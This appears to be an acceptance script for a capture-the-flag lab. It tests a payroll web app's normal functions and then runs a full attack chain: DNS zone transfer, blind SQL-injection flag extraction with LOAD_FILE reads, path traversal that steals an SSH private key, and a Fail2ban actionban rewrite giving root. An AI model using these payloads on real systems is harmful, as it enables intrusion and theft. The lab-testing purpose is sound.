#!/usr/bin/env python3
import base64
import os
import re
import socket
import subprocess
import sys
import tempfile
import time
import uuid
from urllib.parse import urlencode
from urllib.request import Request, urlopen

TARGET = os.environ.get("TARGET", "trick-target")
BASE = "http://" + TARGET
DATABASE_FLAG = os.environ["EXPECTED_DATABASE_FLAG"]
FILE_FLAG = os.environ["EXPECTED_FILE_FLAG"]
USER_FLAG = os.environ["EXPECTED_USER_FLAG"]
ROOT_FLAG = os.environ["EXPECTED_ROOT_FLAG"]
KEY_PATH = "/tmp/trick-michael-id_rsa"

def run(args, *, timeout=20, check=True, capture=True):
    return subprocess.run(
        args,
        text=True,
        stdout=subprocess.PIPE if capture else subprocess.DEVNULL,
        stderr=subprocess.PIPE if capture else subprocess.DEVNULL,
        timeout=timeout,
        check=check,
    )

def http(host, path="/", data=None):
    headers = {"Host": host, "User-Agent": "trytopwn-independent-acceptance/1.0"}
    body = None
    if data is not None:
        body = urlencode(data).encode()
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    request = Request(BASE + path, data=body, headers=headers)
    with urlopen(request, timeout=10) as response:
        return response.read().decode("utf-8", errors="replace")

def login_probe(username):
    return http(
        "preprod-payroll.trick.test",
        "/ajax.php?action=login",
        {"username": username, "password": "not-the-password"},
    ).strip()

def extract_blind(expression, expected):
    """Recover a 22-character TTP Flag through the real login Boolean oracle."""
    recovered = []
    for position in range(1, len(expected) + 1):
        low, high = 32, 126
        while low < high:
            middle = (low + high) // 2
            predicate = (
                "ASCII(SUBSTRING((" + expression + ")," +
                str(position) + ",1))>" + str(middle)
            )
            payload = "' OR IF(" + predicate + ",1,0)=1 -- -"
            if login_probe(payload) == "1":
                low = middle + 1
            else:
                high = middle
        recovered.append(chr(low))
    value = "".join(recovered)
    assert value == expected, f"blind SQL extraction mismatch: {value!r}"
    return value

def ssh(command, *, timeout=15, check=True):
    return run(
        [
            "ssh", "-i", KEY_PATH,
            "-o", "BatchMode=yes",
            "-o", "IdentitiesOnly=yes",
            "-o", "StrictHostKeyChecking=no",
            "-o", "UserKnownHostsFile=/dev/null",
            "-o", "ConnectTimeout=5",
            "michael@" + TARGET,
            command,
        ],
        timeout=timeout,
        check=check,
    )

def main():
    print("== DNS reconnaissance ==")
    target_ip = socket.gethostbyname(TARGET)
    reverse = run(["dig", "-x", target_ip, "@" + TARGET, "+short"]).stdout.strip()
    assert reverse == "trick.test.", f"unexpected PTR: {reverse!r}"
    axfr = run(["dig", "axfr", "trick.test", "@" + TARGET]).stdout
    assert "preprod-payroll.trick.test." in axfr
    assert "preprod-marketing.trick.test." not in axfr
    print("PASS: real PTR response and transferable authoritative zone")

    print("== Virtual-host discovery ==")
    landing = http("trick.test", "/")
    payroll = http("preprod-payroll.trick.test", "/")
    marketing = http("preprod-marketing.trick.test", "/")
    assert "Coming Soon" in landing
    assert "Payroll Management System" in payroll
    assert "Technology that moves your business forward" in marketing
    print("PASS: default, payroll and marketing virtual hosts are distinct")

    # Exercise the public SourceCodester payroll application as an ordinary administrator.
    from http.cookiejar import CookieJar
    from urllib.request import HTTPCookieProcessor, build_opener

    browser = build_opener(HTTPCookieProcessor(CookieJar()))

    def payroll_page(path, form=None):
        headers = {"Host": "preprod-payroll.trick.test"}
        payload = None if form is None else urlencode(form, doseq=True).encode()
        if payload is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        req = Request(BASE + path, data=payload, headers=headers)
        with browser.open(req, timeout=12) as reply:
            return reply.geturl(), reply.read().decode("utf-8", errors="replace")

    def payroll_ajax(action, fields, expected="1"):
        _, body = payroll_page("/ajax.php?action=" + action, fields)
        value = body.strip()
        assert value == expected, f"Payroll action {action} returned {value!r}, expected {expected!r}"
        return value

    def payroll_multipart(action, fields, filename, file_bytes):
        boundary = "----TTPPayroll" + uuid.uuid4().hex
        chunks = []
        for name, value in fields:
            part = (
                "--" + boundary + "\r\n"
                + 'Content-Disposition: form-data; name="' + name + '"\r\n\r\n'
                + value + "\r\n"
            )
            chunks.append(part.encode())
        file_header = (
            "--" + boundary + "\r\n"
            + 'Content-Disposition: form-data; name="img"; filename="' + filename + '"\r\n'
            + "Content-Type: image/png\r\n\r\n"
        )
        chunks.append(file_header.encode() + file_bytes + b"\r\n")
        chunks.append(("--" + boundary + "--\r\n").encode())
        req = Request(
            BASE + "/ajax.php?action=" + action,
            data=b"".join(chunks),
            headers={
                "Host": "preprod-payroll.trick.test",
                "Content-Type": "multipart/form-data; boundary=" + boundary,
            },
        )
        with browser.open(req, timeout=12) as reply:
            return reply.read().decode("utf-8", errors="replace").strip()

    _, valid_login = payroll_page(
        "/ajax.php?action=login",
        {"username": "Enemigosss", "password": "SuperGucciRainbowCake"},
    )
    assert valid_login.strip() == "1", "Ordinary payroll login failed"

    _, dashboard = payroll_page("/index.php?page=home")
    assert "Welcome back Administrator" in dashboard
    for page, marker in (
        ("department", "IT Department"),
        ("position", "Programmer"),
        ("allowances", "Phone"),
        ("deductions", "Cash Advance"),
        ("employee", "Employee List"),
        ("attendance", "Attendance List"),
        ("payroll", "Payroll List"),
        ("users", "Administrator"),
        ("site_settings", "Employee Payroll Management System"),
    ):
        _, rendered = payroll_page("/index.php?page=" + page)
        assert marker in rendered, f"Payroll module {page} did not render its seeded business data"
    print("PASS: original Payroll dashboard, departments, positions, allowances, deductions, employees, attendance, payroll, users and settings pages")

    # Create a normal department/position and a new employee through the
    # application's real AJAX actions, then attach recurring and one-time
    # payroll adjustments. Monthly/semi-monthly rows must accept NULL dates.
    payroll_ajax("save_department", {"name": "TTP Acceptance Operations"})
    _, departments = payroll_page("/index.php?page=department")
    assert "TTP Acceptance Operations" in departments

    payroll_ajax("save_position", {
        "name": "Acceptance Analyst",
        "department_id": "4",
    })
    _, positions = payroll_page("/index.php?page=position")
    assert "Acceptance Analyst" in positions

    payroll_ajax("save_department", {
        "id": "4",
        "name": "TTP Acceptance Operations Updated",
    }, expected="2")
    _, departments = payroll_page("/index.php?page=department")
    assert "TTP Acceptance Operations Updated" in departments

    payroll_ajax("save_allowances", {
        "allowance": "Shift Premium",
        "description": "Acceptance recurring and one-time allowance",
    })
    _, allowances = payroll_page("/index.php?page=allowances")
    assert "Shift Premium" in allowances

    payroll_ajax("save_deductions", {
        "deduction": "Meal Recovery",
        "description": "Acceptance recurring and one-time deduction",
    })
    _, deductions = payroll_page("/index.php?page=deductions")
    assert "Meal Recovery" in deductions

    payroll_ajax("save_employee", {
        "firstname": "Taylor",
        "middlename": "",
        "lastname": "Nguyen",
        "position_id": "5",
        "department_id": "4",
        "salary": "42000",
    })
    _, employee_list = payroll_page("/index.php?page=employee")
    assert "Taylor" in employee_list and "Nguyen" in employee_list
    assert "Employee List" in employee_list
    employee_id = 10

    payroll_ajax("save_employee_allowance", [
        ("employee_id", str(employee_id)),
        ("allowance_id[]", "5"), ("type[]", "2"), ("amount[]", "500"), ("effective_date[]", ""),
        ("allowance_id[]", "5"), ("type[]", "3"), ("amount[]", "250"), ("effective_date[]", "2025-01-15"),
    ])
    payroll_ajax("save_employee_deduction", [
        ("employee_id", str(employee_id)),
        ("deduction_id[]", "4"), ("type[]", "2"), ("amount[]", "100"), ("effective_date[]", ""),
        ("deduction_id[]", "4"), ("type[]", "3"), ("amount[]", "50"), ("effective_date[]", "2025-01-15"),
    ])
    _, employee_detail = payroll_page("/view_employee.php?id=" + str(employee_id))
    assert "Shift Premium" in employee_detail and "Meal Recovery" in employee_detail

    payroll_ajax("save_employee_attendance", [
        ("employee_id[]", str(employee_id)), ("log_type[]", "1"), ("datetime_log[]", "2025-01-15 08:00"),
        ("employee_id[]", str(employee_id)), ("log_type[]", "2"), ("datetime_log[]", "2025-01-15 12:00"),
        ("employee_id[]", str(employee_id)), ("log_type[]", "3"), ("datetime_log[]", "2025-01-15 13:00"),
        ("employee_id[]", str(employee_id)), ("log_type[]", "4"), ("datetime_log[]", "2025-01-15 17:00"),
    ])
    _, attendance = payroll_page("/index.php?page=attendance")
    assert "Taylor" in attendance and "2025-01-15" in attendance

    payroll_ajax("save_payroll", {
        "date_from": "2025-01-15",
        "date_to": "2025-01-15",
        "type": "2",
    })
    payroll_id = 2
    _, edit_form = payroll_page("/manage_payroll.php?id=" + str(payroll_id))
    assert 'name="date_from" value="2025-01-15"' in edit_form
    assert 'name="date_to" value="2025-01-15"' in edit_form
    assert 'value="2" selected' in edit_form

    payroll_ajax("save_payroll", {
        "id": str(payroll_id),
        "date_from": "2025-01-14",
        "date_to": "2025-01-15",
        "type": "2",
    })
    _, edited_form = payroll_page("/manage_payroll.php?id=" + str(payroll_id))
    assert 'name="date_from" value="2025-01-14"' in edited_form
    assert 'name="date_to" value="2025-01-15"' in edited_form

    payroll_ajax("calculate_payroll", {"id": str(payroll_id)})
    _, payroll_items = payroll_page("/index.php?page=payroll_items&id=" + str(payroll_id))
    assert "Taylor" in payroll_items and "Nguyen" in payroll_items
    item_buttons = re.findall(r'class="btn btn-sm btn-outline-primary view_payroll" data-id="(\d+)"', payroll_items)
    assert len(item_buttons) == 2, f"Payroll detail is not scoped to its selected cut-off: {len(item_buttons)} items"
    _, payslip = payroll_page("/view_payslip.php?id=" + item_buttons[-1])
    assert "Shift Premium Allowance" in payslip and "Meal Recovery Deduction" in payslip
    _, print_view = payroll_page("/print_payroll.php?id=" + str(payroll_id))
    assert "Taylor" in print_view
    assert "Angel Jude" not in print_view, "Payroll print view leaked another cut-off"
    print("PASS: department/position/allowance/deduction/employee CRUD, recurring and one-time adjustments, attendance, payroll edit/calculate, scoped payslip and print")

    payroll_ajax("save_user", {
        "name": "Acceptance Staff",
        "username": "accept_staff",
        "password": "acceptance-password",
        "type": "2",
    })
    _, users = payroll_page("/index.php?page=users")
    assert "accept_staff" in users
    payroll_ajax("delete_user", {"id": "2"})
    _, users_after_delete = payroll_page("/index.php?page=users")
    assert "accept_staff" not in users_after_delete
    print("PASS: user creation and deletion")

    _, settings = payroll_page("/index.php?page=site_settings")
    assert "System Name" in settings and "payroll@trick.test" in settings
    payroll_ajax("save_settings", {
        "name": "Trick Payroll Administration",
        "email": "payroll-qa@trick.test",
        "contact": "+1 555 0199",
        "about": "Payroll settings acceptance record",
    })
    _, updated_settings = payroll_page("/index.php?page=site_settings")
    assert "Trick Payroll Administration" in updated_settings
    assert "payroll-qa@trick.test" in updated_settings

    png = base64.b64decode(
        "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+jWZsAAAAASUVORK5CYII="
    )
    upload_result = payroll_multipart("save_settings", [
        ("name", "Trick Payroll Administration"),
        ("email", "payroll-qa@trick.test"),
        ("contact", "+1 555 0199"),
        ("about", "Payroll settings acceptance record with uploaded cover image"),
    ], "acceptance.png", png)
    assert upload_result == "1", f"Payroll cover image upload failed: {upload_result!r}"
    _, uploaded_settings = payroll_page("/index.php?page=site_settings")
    uploaded_image = re.search(r"(\d{14}_[a-f0-9]{12}\.png)", uploaded_settings)
    assert uploaded_image, "Settings page did not persist the uploaded cover image name"
    _, stored_image = payroll_page("/assets/img/" + uploaded_image.group(1))
    assert stored_image, "Uploaded settings image is not web-accessible"
    print("PASS: system settings text and cover-image upload persist")

    # Delete operations must also remove dependent rows rather than leaving
    # stale payroll items, attendance or employee adjustment records behind.
    payroll_ajax("delete_payroll", {"id": str(payroll_id)})
    _, deleted_items = payroll_page("/index.php?page=payroll_items&id=" + str(payroll_id))
    assert "Taylor" not in deleted_items
    payroll_ajax("delete_employee", {"id": str(employee_id)})
    _, employees_after_delete = payroll_page("/index.php?page=employee")
    assert "Taylor" not in employees_after_delete
    payroll_ajax("delete_position", {"id": "5"})
    payroll_ajax("delete_department", {"id": "4"})
    payroll_ajax("delete_allowances", {"id": "5"})
    payroll_ajax("delete_deductions", {"id": "4"})
    print("PASS: payroll and employee deletion clean up dependent records")

    payroll_page("/ajax.php?action=logout")
    _, signed_out = payroll_page("/index.php?page=home")
    assert "Login" in signed_out or "login" in signed_out.lower()
    print("PASS: payroll logout revokes the authenticated session")



    print("== Real SQL injection and database FILE boundary ==")
    assert login_probe("not-a-real-user") == "3"
    assert login_probe("' OR 1=1 -- -") == "1"
    marker = "' OR IF(LOCATE('preprod-marketing.trick.test',LOAD_FILE('/etc/nginx/http.d/trick.conf'))>0,1,0)=1 -- -"
    assert login_probe(marker) == "1", "MariaDB FILE read did not expose the actual Nginx vhost config"
    negative = "' OR IF(LOCATE('not-a-vhost.invalid',LOAD_FILE('/etc/nginx/http.d/trick.conf'))>0,1,0)=1 -- -"
    assert login_probe(negative) == "3", "boolean false condition did not change the response"
    denied_key = "' OR IF(LOAD_FILE('/home/michael/.ssh/id_rsa') IS NULL,1,0)=1 -- -"
    assert login_probe(denied_key) == "1", "MariaDB should not be able to read Michael's mode-0600 private key"
    assert login_probe("' OR IF(1=1,1,0)=1 -- -") == "1", "Boolean IF oracle is not behaving as expected"
    assert login_probe("' OR IF((SELECT COUNT(*) FROM challenge_flags)>0,1,0)=1 -- -") == "1", "SQLi cannot read the Challenge Flag table"
    assert login_probe("' OR IF(ASCII(SUBSTRING((SELECT flag_value FROM challenge_flags WHERE flag_name='payroll'),1,1))=84,1,0)=1 -- -") == "1", "SQLi cannot read the first character of the database Flag"
    database_flag = extract_blind(
        "SELECT flag_value FROM challenge_flags WHERE flag_name='payroll'",
        DATABASE_FLAG,
    )
    assert database_flag == DATABASE_FLAG
    print("PASS: database Flag recovered")
    file_path_sql = "0x2f6574632f6e67696e782f61756469742f706179726f6c6c2d61756469742e747874"
    file_probe = "' OR IF(LENGTH(LOAD_FILE(" + file_path_sql + "))>0,1,0)=1 -- -"
    assert login_probe(file_probe) == "1", "MariaDB cannot read the baked File Disclosure Flag"
    file_flag = extract_blind(
        "TRIM(LOAD_FILE(" + file_path_sql + "))",
        FILE_FLAG,
    )
    assert file_flag == FILE_FLAG
    print("PASS: SQLi Boolean oracle extracted the real MariaDB Challenge Flag")
    print("PASS: LOAD_FILE extracted a separate Flag from a mysql-readable file")
    print("PASS: login SQLi, file-content inference and OS permission boundary")

    print("== Genuine PHP include traversal ==")
    passwd = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//etc/passwd"}),
    )
    assert re.search(r"^michael:x:1001:", passwd, re.M), "nested traversal did not read the real /etc/passwd"
    status = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//proc/self/status"}),
    )
    uid = re.search(r"^Uid:\s+(\d+)", status, re.M)
    assert uid and uid.group(1) == "1001", f"marketing PHP-FPM is not running as michael: {uid.group(0) if uid else 'Uid missing'}"
    private_key = http(
        "preprod-marketing.trick.test",
        "/index.php?" + urlencode({"page": "....//....//....//home/michael/.ssh/id_rsa"}),
    )
    assert "BEGIN OPENSSH PRIVATE KEY" in private_key
    with open(KEY_PATH, "w", encoding="utf-8") as handle:
        handle.write(private_key.strip() + "\n")
    os.chmod(KEY_PATH, 0o600)
    print("PASS: one-pass ../ removal is bypassed; PHP-FPM as michael reads the real SSH key")

    print("== SSH foothold and Fail2ban configuration ==")
    identity = ssh("id").stdout
    assert "uid=1001(michael)" in identity and "security" in identity
    actual_user_flag = ssh("cat /home/michael/user.txt").stdout.strip()
    assert actual_user_flag == USER_FLAG
    sudo_list = ssh("sudo -n -l").stdout
    assert "/etc/init.d/fail2ban restart" in sudo_list
    permissions = ssh(
        "id; ls -ld /etc/fail2ban/action.d; ls -l /etc/fail2ban/action.d/iptables-multiport.conf; "
        "if test -w /etc/fail2ban/action.d; then echo DIR_WRITABLE; else echo DIR_NOT_WRITABLE; fi; "
        "if test -w /etc/fail2ban/action.d/iptables-multiport.conf; then echo FILE_WRITABLE; else echo FILE_NOT_WRITABLE; fi; "
        "grep -n 'before = iptables.conf' /etc/fail2ban/action.d/iptables-multiport.conf; "
        "grep -n 'type = multiport' /etc/fail2ban/action.d/iptables-multiport.conf",
        check=False,
    )
    print(permissions.stdout)
    assert "DIR_WRITABLE" in permissions.stdout, "michael cannot write to the action directory"
    assert "FILE_NOT_WRITABLE" in permissions.stdout, "the existing action file must remain root-owned"
    assert "before = iptables.conf" in permissions.stdout and "type = multiport" in permissions.stdout, "real Fail2ban multiport include missing"
    print("PASS: SSH as michael, User Flag, group-writable action directory and narrowly scoped sudo rule")

    print("== Real Fail2ban action execution as root ==")
    replace_action = (
        "set -eu; "
        "printf '%s\\n' '[INCLUDES]' 'before = iptables.conf' '' '[Definition]' "
        "'type = multiport' "
        "'actionban = cp /root/root.txt /tmp/root.txt; chmod 0644 /tmp/root.txt' "
        "> /tmp/iptables-multiport.conf; "
        "rm /etc/fail2ban/action.d/iptables-multiport.conf; "
        "cp /tmp/iptables-multiport.conf /etc/fail2ban/action.d/iptables-multiport.conf; "
        "sudo /etc/init.d/fail2ban restart"
    )
    restarted = ssh(replace_action, timeout=25)
    assert restarted.returncode == 0, restarted.stderr

    # Keep the same source IP for all failed logins so the real sshd jail bans it.
    for _ in range(4):
        run(
            [
                "sshpass", "-p", "definitely-wrong-password",
                "ssh",
                "-o", "PreferredAuthentications=password",
                "-o", "PubkeyAuthentication=no",
                "-o", "NumberOfPasswordPrompts=1",
                "-o", "StrictHostKeyChecking=no",
                "-o", "UserKnownHostsFile=/dev/null",
                "-o", "ConnectTimeout=4",
                "michael@" + TARGET,
                "true",
            ],
            timeout=8,
            check=False,
        )

    time.sleep(18)  # jail bantime is 15 seconds; reconnect after the real ban expires.
    root_flag = None
    last_error = ""
    for _ in range(8):
        try:
            result = ssh("cat /tmp/root.txt", timeout=8, check=False)
            if result.returncode == 0:
                root_flag = result.stdout.strip()
                break
            last_error = result.stderr
        except Exception as error:
            last_error = str(error)
        time.sleep(2)
    assert root_flag == ROOT_FLAG, f"Fail2ban action did not disclose the real Root Flag: {last_error}"
    print("PASS: modified real iptables-multiport action ran as root and exposed the Root Flag")

    print("PASS: complete DNS -> SQLi/FILE -> nested PHP LFI -> SSH -> Fail2ban root-action chain")

if __name__ == "__main__":
    try:
        main()
    except Exception as error:
        print(f"FAIL: {error}", file=sys.stderr)
        raise
